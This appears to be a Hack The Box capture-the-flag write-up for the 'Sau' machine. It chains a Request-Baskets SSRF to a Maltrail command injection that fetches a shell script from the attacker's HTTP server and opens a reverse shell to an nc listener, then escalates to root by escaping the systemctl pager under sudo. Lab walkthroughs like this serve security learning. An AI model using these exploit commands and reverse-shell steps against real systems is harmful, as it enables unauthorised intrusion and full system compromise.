# Sau

> 🌐 **Web version (formatted with diagrams):** [imagitech.online/writeups/hackthebox/sau](https://imagitech.online/writeups/hackthebox/sau)

[Machine link](https://app.hackthebox.com/machines/Sau)

---

## Machine Information

| | |
|---|---|
| **Name** | Sau |
| **Platform** | Hack The Box |
| **Difficulty** | Easy |
| **OS** | Linux (Ubuntu) |
| **Target** | 10.129.94.133 |
| **Attack vector** | Request-Baskets SSRF, Maltrail command injection, systemd LPE |

Open ports:

```text
22      SSH       OpenSSH 8.2p1
55555   HTTP      Request-Baskets 1.2.1
```

---

## Task 1: Highest open TCP port

```bash
nmap -sC -sV 10.129.94.133
```

```text
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7
80/tcp    filtered http
55555/tcp open  http    Golang net/http server
|_http-title: Request Baskets
```

**Answer:** `55555`

---

## Task 2: Software behind port 55555

The web interface identifies itself in the footer:

![Request-Baskets web interface showing the version in the footer](../../../screenshots/sau-request-baskets.png)

**Answer:** `request-baskets`

---

## Task 3: Request-Baskets version

**Answer:** `1.2.1`

The footer reads "Powered by request-baskets, Version: 1.2.1".

---

## Task 4: The 2023 SSRF CVE

**Answer:** `CVE-2023-27163`

A request to a basket can be redirected to an internal endpoint, which turns the public service into an SSRF proxy.

---

## Task 5: Software behind port 80

Use the [CVE-2023-27163 PoC](https://github.com/lukehebe/CVE-2023-27163-POC):

```bash
git clone https://github.com/lukehebe/CVE-2023-27163-POC/
cd CVE-2023-27163-POC/
vim shell.sh
sudo python3 exploit.py -t 10.129.94.133 -p 55555 -b sau \
  --local-ip 10.10.14.173 --local-port 8000 --payload-file shell.sh
```

```text
[*] Creating basket 'sau' targeting internal endpoint: http://127.0.0.1
[+] Basket created successfully! Token: r-Dy…eNvx
[*] Triggering RCE on http://10.129.94.133:55555/sau/login...
```

Set up a Python HTTP server to serve `shell.sh` and a listener for the reverse shell:

```bash
python3 -m http.server
# 10.129.94.133 - - [01/Dec/2026 04:53:10] "GET /shell.sh HTTP/1.1" 200 -

nc -lvnp 4444
```

```text
Connection received on 10.129.94.133 42298
puma@sau:/opt/maltrail$ id
uid=1001(puma) gid=1001(puma) groups=1001(puma)
```

Visiting `http://10.129.94.133:55555/sau` shows the service behind port 80:

![The internal Maltrail interface reached through the basket](../../../screenshots/sau-maltrail.png)

**Answer:** `Maltrail (v0.53)`

Remember to change the IP in `shell.sh` to your own machine.

---

## Task 6: Command injection path

There is an unauthenticated command injection vulnerability in Maltrail v0.53. Use the [Maltrail v0.53 exploit](https://github.com/spookier/Maltrail-v0.53-Exploit):

```bash
git clone https://github.com/spookier/Maltrail-v0.53-Exploit
cd Maltrail-v0.53-Exploit/
python3 exploit.py 10.10.14.173 4445 http://10.129.94.133:55555/sau
```

```text
Running exploit on http://10.129.94.133:55555/sau/login
```

The first PoC had already done the job, so a second listener caught the shell without further work.

**Answer:** `/login`

---

## Task 7: Application user

```bash
ps aux | grep mailtrail
```

The process runs as `puma`.

**Answer:** `puma`

---

## User Flag

```text
$ whoami
puma
$ cd
$ ls
user.txt
$ cat user.txt
e4db…7090
```

---

## Task 9: sudo binary

```bash
sudo -l
```

```text
User puma may run the following commands on sau:
    (ALL : ALL) NOPASSWD: /usr/bin/systemctl status trail.service
```

**Answer:** `/usr/bin/systemctl`

---

## Task 10: systemd version

```bash
systemd --version
```

```text
systemd 245 (245.4-4ubuntu3.22)
+PAM +AUDIT +SELINUX +IMA +APPARMOR +SMACK +SYSVINIT +UTMP ...
```

**Answer:** `systemd 245 (245.4-4ubuntu3.22)`

---

## Task 11: The 2023 systemd LPE

**Answer:** `CVE-2023-26604`

---

## Root Flag

The pager in `systemctl status` can be escaped into a shell. Run the allowed command and break out:

```bash
sudo systemctl status trail.service
```

```text
WARNING: terminal is not fully functional
-  (press RETURN)!sh
!sh
# whoami
root
# cd /root
# ls
go  root.txt
# cat root.txt
ecf3…9deb
```

![You have solved Sau](../../../screenshots/sau-solved.png)
